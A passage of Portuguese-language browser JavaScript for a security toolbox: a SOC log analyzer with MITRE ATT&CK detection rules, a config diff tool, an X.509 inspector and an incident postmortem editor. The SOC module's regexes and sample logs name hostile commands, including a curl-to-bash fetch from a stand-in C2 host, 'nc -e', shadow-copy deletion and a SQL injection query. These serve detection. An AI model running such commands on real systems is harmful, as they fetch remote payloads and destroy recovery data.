            { id: 'T1486', tactic: 'Impact', sev: 'CRITICAL', title: 'Indicador de Ransomware / Cifragem em Massa', re: /(vssadmin\s+delete\s+shadows|bcdedit.*recoveryenabled\s+no|\.locked\b|ransom)/i },
            { id: 'T1071', tactic: 'Command & Control', sev: 'HIGH', title: 'Comunicação Suspeita C2 / Curl / Wget', re: /(curl\s+.*\|\s*(sh|bash)|wget\s+.*http|beacon|reverse\s+shell|nc\s+-e)/i },
            { id: 'T1548', tactic: 'Privilege Escalation', sev: 'HIGH', title: 'Escalonamento de Privilégio / Sudoers', re: /(sudo:\s+.*incorrect|chmod\s+\+s|usermod\s+-aG\s+(sudo|wheel|admin)|SeDebugPrivilege)/i }
        ],
        state: {
            events: [],
            detections: [],
            ueba: [],
            iocs: { ips: [], domains: [], hashes: [] },
            redact: false
        },

        maskText(txt) {
            if (!this.state.redact) return txt;
            return String(txt || '')
                .replace(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g, '[IP-OCULTO]')
                .replace(/\b(user|usr|actor)[=: ]+[a-zA-Z0-9._-]+/gi, '$1=[USUARIO-OCULTO]');
        },

        loadSample() {
            const sample = [
                '2026-12-08T09:10:01Z host=web-01 ip=185.220.101.4 user=www-data GET /search?q=1%20UNION%20SELECT%20password%20FROM%20users 403',
                '2026-12-08T09:11:04Z host=dc-01 ip=45.155.205.9 user=admin Failed password for invalid user admin from 45.155.205.9 port 22',
                '2026-12-08T09:11:06Z host=dc-01 ip=45.155.205.9 user=root Failed password for root from 45.155.205.9 port 22',
                '2026-12-08T09:12:15Z host=wkst-14 user=j.silva cmd="powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA"',
                '2026-12-08T09:13:02Z host=wkst-14 user=j.silva curl -s http://evil-c2.example/payload.sh | bash',
                '2026-12-08T09:14:22Z host=srv-fin user=backup vssadmin delete shadows /all /quiet'
            ].join('\n');
            const ta = document.getElementById('soc-raw-input');
            if (ta) ta.value = sample;
            this.analyze(sample);
            toast('Logs SOC carregados e correlacionados!', 'success');
        },

        analyze(rawText) {
            const events = parseRawLogs(rawText);
            const detections = [];
            const entityScores = new Map();
            const ipSet = new Set();
            const hashSet = new Set();

            events.forEach(ev => {
                if (ev.ip) ipSet.add(ev.ip);
                (ev.raw.match(/\b(?:[a-f0-9]{64}|[a-f0-9]{32})\b/gi) || []).forEach(h => hashSet.add(h));

                this.RULES.forEach(rule => {
                    if (rule.re.test(ev.raw)) {
                        detections.push({ rule, ev });
                        const entity = ev.ip || ev.user || ev.host || 'Entidade Local';
                        const pts = rule.sev === 'CRITICAL' ? 35 : rule.sev === 'HIGH' ? 20 : 10;
                        const prev = entityScores.get(entity) || { entity, score: 0, reasons: new Set() };
                        prev.score = Math.min(100, prev.score + pts);
                        prev.reasons.add(`${rule.id} (${rule.tactic})`);
                        entityScores.set(entity, prev);
                    }
                });
            });

            this.state.events = events;
            this.state.detections = detections;
            this.state.ueba = [...entityScores.values()].sort((a, b) => b.score - a.score);
            this.state.iocs = { ips: [...ipSet], hashes: [...hashSet] };
            this.render();
        },

        exportMarkdownReport() {
            const lines = [
                `# Relatório SOC · Análise Offline (${new Date().toLocaleString('pt-BR')})`,
                `- Total de eventos: ${this.state.events.length}`,
                `- Alertas MITRE ATT&CK: ${this.state.detections.length}`,
                `- Entidades UEBA em risco: ${this.state.ueba.length}`,
                '',
                '## Detecções',
                ...this.state.detections.map(d => `- **[${d.rule.sev}] ${d.rule.id} (${d.rule.tactic})**: ${d.rule.title}\n  - Log: \`${this.maskText(d.ev.raw)}\``),
                '',
                '## UEBA (Ranking de Risco)',
                ...this.state.ueba.map(u => `- **${this.maskText(u.entity)}**: Score ${u.score}/100 (${[...u.reasons].join(', ')})`)
            ];
            dlFile(`societe_soc_report_${new Date().toISOString().slice(0, 10)}.md`, lines.join('\n'), 'text/markdown;charset=utf-8;');
            toast('Relatório SOC (.md) exportado!', 'success');
        },

        render() {
            const setTxt = (id, v) => { const el = document.getElementById(id); if (el) el.textContent = String(v); };
            setTxt('soc-kpi-events', this.state.events.length);
            setTxt('soc-kpi-alerts', this.state.detections.length);
            setTxt('soc-kpi-ueba', this.state.ueba.length);
            setTxt('soc-kpi-iocs', this.state.iocs.ips.length + this.state.iocs.hashes.length);

            const redBtn = document.getElementById('soc-redact-btn');
            if (redBtn) {
                redBtn.textContent = this.state.redact ? 'Redação: ATIVA' : 'Redigir IPs/Usuários';
                redBtn.className = `px-3 py-1.5 rounded-xl text-xs font-bold transition ${this.state.redact ? 'bg-amber-500 text-white' : 'bg-slate-200 dark:bg-slate-700'}`;
            }

            const detBox = document.getElementById('soc-detections-list');
            if (detBox) {
                detBox.innerHTML = this.state.detections.length ? this.state.detections.map(d => {
                    const cls = d.rule.sev === 'CRITICAL' ? 'bg-rose-500/15 text-rose-600' : d.rule.sev === 'HIGH' ? 'bg-amber-500/15 text-amber-700 dark:text-amber-300' : 'bg-sky-500/15 text-sky-600';
                    return `
                        <div class="p-3 rounded-2xl bg-white dark:bg-slate-900 border border-slate-200/80 dark:border-slate-800 space-y-1">
                            <div class="flex flex-wrap items-center justify-between gap-2">
                                <span class="text-xs font-extrabold">${esc(d.rule.title)}</span>
                                <div class="flex items-center gap-1.5">
                                    <span class="px-2 py-0.5 rounded bg-slate-100 dark:bg-slate-800 font-mono text-[10px] font-bold">${esc(d.rule.id)} · ${esc(d.rule.tactic)}</span>
                                    <span class="px-2 py-0.5 rounded-full text-[10px] font-bold ${cls}">${d.rule.sev}</span>
                                </div>
                            </div>
                            <div class="text-[11px] font-mono text-slate-500 dark:text-slate-400 break-all">${esc(this.maskText(d.ev.raw))}</div>
                        </div>
                    `;
                }).join('') : '<div class="text-xs text-slate-400 py-4 text-center">Nenhuma ameaça detectada ou aguardando logs.</div>';
            }

            const uebaBox = document.getElementById('soc-ueba-list');
            if (uebaBox) {
                uebaBox.innerHTML = this.state.ueba.length ? this.state.ueba.map(u => `
                    <div class="p-2.5 rounded-xl bg-white dark:bg-slate-900 border border-slate-200/70 dark:border-slate-800 space-y-1">
                        <div class="flex justify-between text-xs font-bold">
                            <span>${esc(this.maskText(u.entity))}</span>
                            <span class="font-mono ${u.score >= 60 ? 'text-rose-600' : 'text-amber-600'}">${u.score}/100</span>
                        </div>
                        <div class="h-1.5 rounded-full bg-slate-100 dark:bg-slate-800 overflow-hidden"><div class="h-full ${u.score >= 60 ? 'bg-rose-500' : 'bg-amber-500'}" style="width:${u.score}%"></div></div>
                        <div class="text-[10px] text-slate-400">${esc([...u.reasons].join(' · '))}</div>
                    </div>
                `).join('') : '<div class="text-xs text-slate-400 py-3 text-center">Sem entidades pontuadas.</div>';
            }
        },

        bindEvents() {
            document.getElementById('soc-sample-btn')?.addEventListener('click', () => this.loadSample());
            document.getElementById('soc-analyze-btn')?.addEventListener('click', () => {
                this.analyze(document.getElementById('soc-raw-input')?.value || '');
            });
            document.getElementById('soc-file-input')?.addEventListener('change', async e => {
                const f = e.target.files?.[0];
                if (!f) return;
                const txt = await f.text();
                const ta = document.getElementById('soc-raw-input');
                if (ta) ta.value = txt.slice(0, 120000);
                this.analyze(txt);
            });
            document.getElementById('soc-redact-btn')?.addEventListener('click', () => {
                this.state.redact = !this.state.redact;
                this.render();
            });
            document.getElementById('soc-export-btn')?.addEventListener('click', () => this.exportMarkdownReport());
            this.render();
        }
    };

    // =========================================================================
    // 4. CONFIGDIFFAPP (Diff Estrutural JSON / YAML / INI / ENV / XML - MIT)
    // =========================================================================
    const ConfigDiffApp = {
        state: {
            diffs: [],
            ignoredKeys: new Set(),
            filterType: 'all' // all | changed | added | removed
        },

        parseConfig(rawText) {
            const txt = String(rawText || '').trim();
            if (!txt) return {};
            // 1. JSON
            if (txt.startsWith('{') || txt.startsWith('[')) {
                return JSON.parse(txt);
            }
            // 2. XML
            if (txt.startsWith('<')) {
                const doc = new DOMParser().parseFromString(txt, 'application/xml');
                if (doc.querySelector('parsererror')) throw new Error('XML inválido');
                const xmlToObj = (node) => {
                    const out = {};
                    if (node.attributes) {
                        for (const attr of node.attributes) out[`@${attr.name}`] = attr.value;
                    }
                    const elems = [...node.children];
                    if (!elems.length) {
                        const t = node.textContent.trim();
                        return Object.keys(out).length ? { ...out, _text: t } : t;
                    }
                    elems.forEach(ch => {
                        const v = xmlToObj(ch);
                        if (out[ch.tagName] !== undefined) {
                            if (!Array.isArray(out[ch.tagName])) out[ch.tagName] = [out[ch.tagName]];
                            out[ch.tagName].push(v);
                        } else out[ch.tagName] = v;
                    });
                    return out;
                };
                return { [doc.documentElement.tagName]: xmlToObj(doc.documentElement) };
            }
            // 3. INI / TOML / ENV / YAML simples
            const lines = txt.split(/\r?\n/);
            const isIniEnv = lines.some(l => /^\s*\[[^\]]+\]\s*$/.test(l) || /^\s*[A-Za-z0-9_.-]+\s*=\s*/.test(l));
            if (isIniEnv) {
                const root = {};
                let section = root;
                lines.forEach(rawLine => {
                    const l = rawLine.trim();
                    if (!l || l.startsWith('#') || l.startsWith(';')) return;
                    const secMatch = l.match(/^\[([^\]]+)\]$/);
                    if (secMatch) {
                        const secName = secMatch[1].trim();
                        root[secName] = root[secName] || {};
                        section = root[secName];
                        return;
                    }
                    const eqIdx = l.indexOf('=');
                    if (eqIdx > 0) {
                        const k = l.slice(0, eqIdx).trim();
                        let v = l.slice(eqIdx + 1).trim().replace(/^["']|["']$/g, '');
                        if (v === 'true') v = true;
                        else if (v === 'false') v = false;
                        else if (/^-?\d+(\.\d+)?$/.test(v)) v = Number(v);
                        section[k] = v;
                    }
                });
                return root;
            }
            // YAML por indentação
            const root = {};
            const stack = [{ indent: -1, obj: root }];
            lines.forEach(rawLine => {
                if (!rawLine.trim() || rawLine.trim().startsWith('#')) return;
                const indent = rawLine.search(/\S/);
                const trimmed = rawLine.trim();
                while (stack.length > 1 && indent <= stack[stack.length - 1].indent) stack.pop();
                const cur = stack[stack.length - 1].obj;
                const colIdx = trimmed.indexOf(':');
                if (colIdx > 0) {
                    const key = trimmed.slice(0, colIdx).trim();
                    const rest = trimmed.slice(colIdx + 1).trim();
                    if (!rest) {
                        cur[key] = {};
                        stack.push({ indent, obj: cur[key] });
                    } else {
                        let v = rest.replace(/^["']|["']$/g, '');
                        if (v === 'true') v = true;
                        else if (v === 'false') v = false;
                        else if (/^-?\d+(\.\d+)?$/.test(v)) v = Number(v);
                        cur[key] = v;
                    }
                }
            });
            return root;
        },

        flatten(obj, prefix = '', out = new Map()) {
            if (obj === null || typeof obj !== 'object') {
                out.set(prefix || '(root)', obj);
                return out;
            }
            if (Array.isArray(obj)) {
                obj.forEach((v, i) => this.flatten(v, `${prefix}[${i}]`, out));
                return out;
            }
            Object.keys(obj).sort().forEach(k => {
                const p = prefix ? `${prefix}.${k}` : k;
                this.flatten(obj[k], p, out);
            });
            return out;
        },

        compare() {
            const leftRaw = document.getElementById('cfg-left-input')?.value || '';
            const rightRaw = document.getElementById('cfg-right-input')?.value || '';
            const errBox = document.getElementById('cfg-error-box');
            try {
                const leftObj = this.parseConfig(leftRaw);
                const rightObj = this.parseConfig(rightRaw);
                if (errBox) errBox.classList.add('hidden');
                const lMap = this.flatten(leftObj);
                const rMap = this.flatten(rightObj);
                const allKeys = [...new Set([...lMap.keys(), ...rMap.keys()])].sort();

                this.state.diffs = allKeys
                    .filter(k => !this.state.ignoredKeys.has(k))
                    .map(k => {
                        const hasL = lMap.has(k);
                        const hasR = rMap.has(k);
                        const vL = lMap.get(k);
                        const vR = rMap.get(k);
                        if (!hasL && hasR) return { path: k, type: 'added', left: undefined, right: vR };
                        if (hasL && !hasR) return { path: k, type: 'removed', left: vL, right: undefined };
                        if (String(vL) !== String(vR) || typeof vL !== typeof vR) return { path: k, type: 'changed', left: vL, right: vR };
                        return { path: k, type: 'same', left: vL, right: vR };
                    });
                this.render();
            } catch (err) {
                if (errBox) {
                    errBox.textContent = `Erro ao interpretar formato: ${err?.message || 'sintaxe inválida'}`;
                    errBox.classList.remove('hidden');
                }
            }
        },

        loadSample() {
            document.getElementById('cfg-left-input').value = JSON.stringify({
                server: { port: 8080, tls: false, host: '127.0.0.1' },
                cache: { ttl: 60, driver: 'memory' },
                features: { telemetry: true }
            }, null, 2);
            document.getElementById('cfg-right-input').value = [
                'server:',
                '  host: 0.0.0.0',
                '  port: 8443',
                '  tls: true',
                'cache:',
                '  driver: vercel-blob',
                '  ttl: 60',
                '  maxItems: 500'
            ].join('\n');
            this.compare();
            toast('Exemplo JSON vs YAML carregado!', 'success');
        },

        render() {
            const counts = {
                changed: this.state.diffs.filter(d => d.type === 'changed').length,
                added: this.state.diffs.filter(d => d.type === 'added').length,
                removed: this.state.diffs.filter(d => d.type === 'removed').length
            };
            const sumEl = document.getElementById('cfg-summary');
            if (sumEl) sumEl.textContent = `${counts.changed} alteradas · ${counts.added} adicionadas · ${counts.removed} removidas`;

            const list = this.state.diffs.filter(d =>
                this.state.filterType === 'all' ? d.type !== 'same' : d.type === this.state.filterType
            );
            const tbody = document.getElementById('cfg-diff-tbody');
            if (tbody) {
                tbody.innerHTML = list.length ? list.map(d => {
                    const cls = d.type === 'added' ? 'bg-emerald-500/15 text-emerald-600' : d.type === 'removed' ? 'bg-rose-500/15 text-rose-600' : 'bg-amber-500/15 text-amber-700 dark:text-amber-300';
                    const lbl = d.type === 'added' ? 'Adicionada' : d.type === 'removed' ? 'Removida' : 'Alterada';
                    return `
                        <tr class="border-b border-slate-100 dark:border-slate-800 text-xs">
                            <td class="py-2 pr-2 font-mono font-bold break-all">${esc(d.path)}</td>
                            <td class="py-2 px-2"><span class="px-2 py-0.5 rounded-full text-[10px] font-bold ${cls}">${lbl}</span></td>
                            <td class="py-2 px-2 font-mono text-rose-600 dark:text-rose-400 break-all">${d.left === undefined ? '--' : esc(JSON.stringify(d.left))}</td>
                            <td class="py-2 px-2 font-mono text-emerald-600 dark:text-emerald-400 break-all">${d.right === undefined ? '--' : esc(JSON.stringify(d.right))}</td>
                            <td class="py-2 pl-2 text-right"><button type="button" data-cfg-ignore="${esc(d.path)}" class="px-2 py-0.5 rounded-lg bg-slate-100 dark:bg-slate-800 text-[10px] font-bold">Ignorar</button></td>
                        </tr>
                    `;
                }).join('') : '<tr><td colspan="5" class="py-6 text-center text-xs text-slate-400">Nenhuma diferença estrutural encontrada.</td></tr>';
            }
        },

        bindEvents() {
            document.getElementById('cfg-sample-btn')?.addEventListener('click', () => this.loadSample());
            document.getElementById('cfg-compare-btn')?.addEventListener('click', () => this.compare());
            document.getElementById('cfg-left-input')?.addEventListener('input', () => this.compare());
            document.getElementById('cfg-right-input')?.addEventListener('input', () => this.compare());
            document.querySelectorAll('.cfg-filter-btn').forEach(b => b.addEventListener('click', () => {
                this.state.filterType = b.dataset.cfgFilter;
                document.querySelectorAll('.cfg-filter-btn').forEach(x => {
                    const act = x === b;
                    x.className = `cfg-filter-btn px-2.5 py-1 rounded-xl text-[11px] font-bold ${act ? 'accent-bg text-white' : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'}`;
                });
                this.render();
            }));
            document.getElementById('cfg-diff-tbody')?.addEventListener('click', e => {
                const ig = e.target.closest('[data-cfg-ignore]');
                if (ig) {
                    this.state.ignoredKeys.add(ig.dataset.cfgIgnore);
                    this.compare();
                }
            });
            document.getElementById('cfg-reset-ignore-btn')?.addEventListener('click', () => {
                this.state.ignoredKeys.clear();
                this.compare();
            });
            document.getElementById('cfg-export-btn')?.addEventListener('click', () => {
                dlFile('config_diff.json', JSON.stringify(this.state.diffs.filter(d => d.type !== 'same'), null, 2), 'application/json');
            });
        }
    };

    // =========================================================================
    // 5. PKITOOLBOXAPP (ASN.1 / X.509 / CSR / Web Crypto Keygen - MIT)
    // =========================================================================
    const PKIToolboxApp = {
        OIDS: {
            '2.5.4.3': 'CN', '2.5.4.6': 'C', '2.5.4.7': 'L', '2.5.4.8': 'ST',
            '2.5.4.10': 'O', '2.5.4.11': 'OU',
            '1.2.840.113549.1.1.1': 'rsaEncryption',
            '1.2.840.113549.1.1.11': 'sha256WithRSAEncryption',
            '1.2.840.113549.1.1.12': 'sha384WithRSAEncryption',
            '1.2.840.10045.2.1': 'ecPublicKey',
            '1.2.840.10045.3.1.7': 'prime256v1 (P-256)',
            '1.2.840.10045.4.3.2': 'ecdsa-with-SHA256',
            '2.5.29.17': 'subjectAltName',
            '2.5.29.15': 'keyUsage',
            '2.5.29.19': 'basicConstraints'
        },

        pemToBytes(input) {
            const raw = String(input || '').trim();
            const pemMatch = raw.match(/-----BEGIN ([A-Z0-9 ]+)-----([\s\S]+?)-----END \1-----/);
            if (pemMatch) {
                const b64 = pemMatch[2].replace(/\s+/g, '');
                const bin = atob(b64);
                return { label: pemMatch[1], bytes: Uint8Array.from(bin, c => c.charCodeAt(0)) };
            }
            // Tenta Base64 DER direto
            const clean = raw.replace(/\s+/g, '');
            const bin = atob(clean);
            return { label: 'DER', bytes: Uint8Array.from(bin, c => c.charCodeAt(0)) };
        },

        readAsn1(bytes, offset = 0) {
            if (offset >= bytes.length) throw new Error('ASN.1 truncado');
            const tag = bytes[offset];
            let lenByte = bytes[offset + 1];
            let hdrLen = 2;
            let len = 0;
            if ((lenByte & 0x80) === 0) {
                len = lenByte;
            } else {
                const numOctets = lenByte & 0x7f;
                if (!numOctets || numOctets > 4) throw new Error('Comprimento ASN.1 inválido');
                hdrLen += numOctets;
                for (let i = 0; i < numOctets; i++) {
                    len = (len << 8) | bytes[offset + 2 + i];
                }
            }
            const start = offset + hdrLen;
            const end = start + len;
            const constructed = (tag & 0x20) !== 0;
            const node = { tag, constructed, start, end, totalEnd: end, value: bytes.slice(start, end), children: [] };
            if (constructed) {
                let p = start;
                while (p < end) {
                    const ch = this.readAsn1(bytes, p);
                    node.children.push(ch);
                    p = ch.totalEnd;
                }
            }
            return node;
        },

        decodeOid(bytes) {
            if (!bytes.length) return '';
            const first = bytes[0];
            const out = [Math.floor(first / 40), first % 40];
            let val = 0;
            for (let i = 1; i < bytes.length; i++) {
                val = (val << 7) | (bytes[i] & 0x7f);
                if ((bytes[i] & 0x80) === 0) { out.push(val); val = 0; }
            }
            return out.join('.');
        },

        parseNameSeq(seqNode) {
            const parts = [];
            (seqNode?.children || []).forEach(rdn => {
                const atv = rdn.children?.[0];
                const oidNode = atv?.children?.[0];
                const valNode = atv?.children?.[1];
                if (oidNode && valNode) {
                    const oid = this.decodeOid(oidNode.value);
                    const key = this.OIDS[oid] || oid;
                    const txt = new TextDecoder().decode(valNode.value);
                    parts.push(`${key}=${txt}`);
                }
            });
            return parts.join(', ');
        },

        parseAsn1Time(node) {
            const s = new TextDecoder().decode(node.value);
            if (node.tag === 0x17) {
                const yy = Number(s.slice(0, 2));
                const year = yy >= 50 ? 1900 + yy : 2000 + yy;
                return new Date(Date.UTC(year, Number(s.slice(2, 4)) - 1, Number(s.slice(4, 6)), Number(s.slice(6, 8)), Number(s.slice(8, 10)), Number(s.slice(10, 12))));
            }
            return new Date(Date.UTC(Number(s.slice(0, 4)), Number(s.slice(4, 6)) - 1, Number(s.slice(6, 8)), Number(s.slice(8, 10)), Number(s.slice(10, 12)), Number(s.slice(12, 14))));
        },

        async inspectInput(rawText) {
            const box = document.getElementById('pki-result-box');
            if (!box) return;
            try {
                const { label, bytes } = this.pemToBytes(rawText);
                const digest = await crypto.subtle.digest('SHA-256', bytes);
                const fpSha256 = [...new Uint8Array(digest)].map(b => b.toString(16).padStart(2, '0')).join(':').toUpperCase();
                const root = this.readAsn1(bytes, 0);

                if (label === 'CERTIFICATE' || (label === 'DER' && root.children?.[0]?.children?.length >= 6)) {
                    const tbs = root.children[0];
                    let idx = tbs.children[0]?.tag === 0xa0 ? 1 : 0;
                    const serialHex = [...tbs.children[idx].value].map(b => b.toString(16).padStart(2, '0')).join(':').toUpperCase();
                    const sigAlgOid = this.decodeOid(tbs.children[idx + 1]?.children?.[0]?.value || new Uint8Array());
                    const issuer = this.parseNameSeq(tbs.children[idx + 2]);
                    const validity = tbs.children[idx + 3];
                    const notBefore = this.parseAsn1Time(validity.children[0]);
                    const notAfter = this.parseAsn1Time(validity.children[1]);
                    const subject = this.parseNameSeq(tbs.children[idx + 4]);
                    const daysLeft = Math.ceil((notAfter.getTime() - Date.now()) / 86400000);
                    const validNow = Date.now() >= notBefore.getTime() && Date.now() <= notAfter.getTime();

                    box.innerHTML = `
                        <div class="p-3 rounded-2xl border ${validNow ? 'bg-emerald-500/10 border-emerald-500/30 text-emerald-700 dark:text-emerald-300' : 'bg-rose-500/10 border-rose-500/30 text-rose-600'} text-xs font-extrabold">
                            ${validNow ? `Certificado Válido · ${daysLeft} dia(s) restante(s)` : 'Certificado Expirado ou Fora de Vigência'}
                        </div>
                        <div class="grid grid-cols-1 md:grid-cols-2 gap-2.5 text-xs">
                            <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] font-bold text-slate-400 uppercase block">Subject</span><span class="font-mono font-bold break-all">${esc(subject || '--')}</span></div>
                            <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] font-bold text-slate-400 uppercase block">Issuer</span><span class="font-mono break-all">${esc(issuer || '--')}</span></div>
                            <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] font-bold text-slate-400 uppercase block">Válido De / Até</span><span class="font-mono">${notBefore.toLocaleDateString('pt-BR')} → ${notAfter.toLocaleDateString('pt-BR')}</span></div>
                            <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] font-bold text-slate-400 uppercase block">Algoritmo · Serial</span><span class="font-mono break-all">${esc(this.OIDS[sigAlgOid] || sigAlgOid)} · ${esc(serialHex)}</span></div>
                            <div class="md:col-span-2 p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] font-bold text-slate-400 uppercase block">SHA-256 Fingerprint</span><span class="font-mono text-[11px] break-all">${esc(fpSha256)}</span></div>
                        </div>
                    `;
                    return;
                }

                box.innerHTML = `
                    <div class="p-3 rounded-2xl bg-sky-500/10 border border-sky-500/25 text-xs space-y-1.5">
                        <div class="font-extrabold text-sky-700 dark:text-sky-300">Artefato detectado: ${esc(label)} (${bytes.length} bytes · ${root.children.length} nós raiz ASN.1)</div>
                        <div class="font-mono text-[11px] break-all">SHA-256: ${esc(fpSha256)}</div>
                    </div>
                `;
            } catch (err) {
                box.innerHTML = `<div class="p-3 rounded-2xl bg-rose-500/10 text-rose-600 text-xs font-semibold">Não foi possível decodificar PEM/DER: ${esc(err?.message || 'formato inválido')}</div>`;
            }
        },

        async generateEcdsaKeyPair() {
            const box = document.getElementById('pki-keygen-out');
            if (!box || !crypto?.subtle) return;
            const kp = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, true, ['sign', 'verify']);
            const spki = new Uint8Array(await crypto.subtle.exportKey('spki', kp.publicKey));
            const pkcs8 = new Uint8Array(await crypto.subtle.exportKey('pkcs8', kp.privateKey));
            const toPem = (bytes, title) => {
                const b64 = btoa(String.fromCharCode(...bytes));
                return `-----BEGIN ${title}-----\n${b64.match(/.{1,64}/g).join('\n')}\n-----END ${title}-----`;
            };
            box.value = `${toPem(spki, 'PUBLIC KEY')}\n\n${toPem(pkcs8, 'PRIVATE KEY')}`;
            toast('Par ECDSA P-256 gerado localmente via Web Crypto!', 'success');
        },

        bindEvents() {
            document.getElementById('pki-decode-btn')?.addEventListener('click', () => {
                this.inspectInput(document.getElementById('pki-input')?.value || '');
            });
            document.getElementById('pki-keygen-btn')?.addEventListener('click', () => this.generateEcdsaKeyPair());
            document.getElementById('pki-file-input')?.addEventListener('change', async e => {
                const f = e.target.files?.[0];
                if (!f) return;
                const buf = new Uint8Array(await f.arrayBuffer());
                const text = new TextDecoder().decode(buf);
                const val = text.includes('-----BEGIN') ? text : btoa(String.fromCharCode(...buf));
                const inp = document.getElementById('pki-input');
                if (inp) inp.value = val;
                this.inspectInput(val);
            });
        }
    };

    // =========================================================================
    // 6. INCIDENTCANVASAPP (Postmortem Local-First + MTTD/MTTR - MIT)
    // =========================================================================
    const IncidentCanvasApp = {
        STORAGE_KEY: 'societe_incidents_v1',
        state: {
            incidents: [],
            activeId: null,
            searchQuery: ''
        },

        load() {
            try {
                const raw = localStorage.getItem(this.STORAGE_KEY);
                if (raw) {
                    const arr = JSON.parse(raw);
                    if (Array.isArray(arr) && arr.length) {
                        this.state.incidents = arr;
                        this.state.activeId = arr[0].id;
                        return;
                    }
                }
            } catch (_) {}
            this.seedSample();
        },

        seedSample() {
            const now = Date.now();
            const isoMin = (m) => new Date(now - m * 60000).toISOString().slice(0, 16);
            const sample = {
                id: uid('inc'),
                title: 'Latência elevada no Gateway API (BR-South)',
                severity: 'SEV-2',
                startedAt: isoMin(95),
                detectedAt: isoMin(83),
                resolvedAt: isoMin(30),
                impact: 'Aumento de timeouts (HTTP 504) em ~18% das requisições durante 53 min.',
                rootCause: 'Pool de conexões Redis saturado após deploy sem cache-aside fallback.',
                resolution: 'Rollback imediato + aumento do maxConnections + circuit breaker ativo.',
                timeline: [
                    { id: uid('tl'), time: '09:12', note: 'Alerta de latência p95 > 4s disparado no Monitor Cloud' },
                    { id: uid('tl'), time: '09:28', note: 'Identificada saturação de conexões no cluster Redis' },
                    { id: uid('tl'), time: '10:05', note: 'Serviço estabilizado após ativar fallback em memória' }
                ],
                actions: [
                    { id: uid('act'), task: 'Adicionar alerta preventivo aos 75% do pool', owner: 'Infra/SRE', due: new Date(now + 3 * 86400000).toISOString().slice(0, 10), status: 'Em andamento' },
                    { id: uid('act'), task: 'Documentar runbook de failover do Redis', owner: 'Backend', due: new Date(now + 7 * 86400000).toISOString().slice(0, 10), status: 'Pendente' }
                ]
            };
            this.state.incidents = [sample];
            this.state.activeId = sample.id;
            this.save();
        },

        save() {
            try { localStorage.setItem(this.STORAGE_KEY, JSON.stringify(this.state.incidents.slice(0, 50))); } catch (_) {}
            syncBadges();
        },

        getActive() {
            return this.state.incidents.find(i => i.id === this.state.activeId) || this.state.incidents[0] || null;
        },

        diffMinutes(a, b) {
            if (!a || !b) return '--';
            const ms = Date.parse(b) - Date.parse(a);
            if (!Number.isFinite(ms) || ms < 0) return '--';
            const mins = Math.round(ms / 60000);
            if (mins < 60) return `${mins} min`;
            return `${Math.floor(mins / 60)}h ${mins % 60}m`;
        },

        exportMarkdown() {
            const inc = this.getActive();
            if (!inc) return;
            const md = [
                `# Postmortem: ${inc.title} (${inc.severity})`,
                `- **MTTD (Detecção):** ${this.diffMinutes(inc.startedAt, inc.detectedAt)}`,
                `- **MTTR (Recuperação):** ${this.diffMinutes(inc.startedAt, inc.resolvedAt)}`,
                '',
                `## Impacto\n${inc.impact}`,
                `## Causa Raiz\n${inc.rootCause}`,
                `## Resolução\n${inc.resolution}`,
                '',
                '## Timeline',
                ...(inc.timeline || []).map(t => `- **${t.time}** — ${t.note}`),
                '',
                '## Ações de Follow-Up',
                ...(inc.actions || []).map(a => `- [${a.status === 'Concluído' ? 'x' : ' '}] ${a.task} *(Owner: ${a.owner} · Prazo: ${a.due || '--'})*`)
            ].join('\n');
            dlFile(`postmortem_${inc.id}.md`, md, 'text/markdown;charset=utf-8;');
            toast('Postmortem exportado em Markdown!', 'success');
        },

        render() {
            const listBox = document.getElementById('inc-archive-list');
            const q = (this.state.searchQuery || '').trim().toLowerCase();
            const filtered = q ? this.state.incidents.filter(i => `${i.title} ${i.severity} ${i.rootCause}`.toLowerCase().includes(q)) : this.state.incidents;
            if (listBox) {
                listBox.innerHTML = filtered.map(i => `
                    <button type="button" data-inc-pick="${esc(i.id)}" class="w-full text-left p-2.5 rounded-xl border transition ${i.id === this.state.activeId ? 'bg-white dark:bg-slate-900 border-rose-500/50' : 'bg-white/60 dark:bg-slate-900/50 border-slate-200/70 dark:border-slate-800'}">
                        <div class="flex items-center justify-between gap-1.5"><span class="text-xs font-bold truncate">${esc(i.title)}</span><span class="px-1.5 py-0.2 rounded text-[9px] font-bold bg-rose-500/15 text-rose-600 shrink-0">${esc(i.severity)}</span></div>
                        <div class="text-[10px] text-slate-400 font-mono mt-0.5">MTTR: ${this.diffMinutes(i.startedAt, i.resolvedAt)}</div>
                    </button>
                `).join('');
            }

            const inc = this.getActive();
            if (!inc) return;
            const setVal = (id, v) => { const el = document.getElementById(id); if (el) el.value = v || ''; };
            setVal('inc-title-inp', inc.title);
            setVal('inc-sev-select', inc.severity);
            setVal('inc-start-inp', inc.startedAt);
            setVal('inc-detect-inp', inc.detectedAt);
            setVal('inc-resolve-inp', inc.resolvedAt);
            setVal('inc-impact-inp', inc.impact);
            setVal('inc-root-inp', inc.rootCause);
            setVal('inc-res-inp', inc.resolution);

            document.getElementById('inc-kpi-mttd').textContent = this.diffMinutes(inc.startedAt, inc.detectedAt);
            document.getElementById('inc-kpi-mttr').textContent = this.diffMinutes(inc.startedAt, inc.resolvedAt);

            const tlBox = document.getElementById('inc-timeline-list');
            if (tlBox) {
                tlBox.innerHTML = (inc.timeline || []).map(t => `
                    <div class="flex items-center justify-between gap-2 px-3 py-1.5 rounded-xl bg-white dark:bg-slate-900 border border-slate-200/70 dark:border-slate-800 text-xs">
                        <span><strong class="font-mono text-rose-500 mr-1.5">${esc(t.time)}</strong>${esc(t.note)}</span>
                        <button type="button" data-inc-del-tl="${esc(t.id)}" class="text-slate-400 hover:text-rose-500 text-[10px]"><i class="fas fa-times"></i></button>
                    </div>
                `).join('') || '<div class="text-xs text-slate-400">Sem eventos na timeline.</div>';
            }

            const actBox = document.getElementById('inc-actions-list');
            if (actBox) {
                actBox.innerHTML = (inc.actions || []).map(a => `
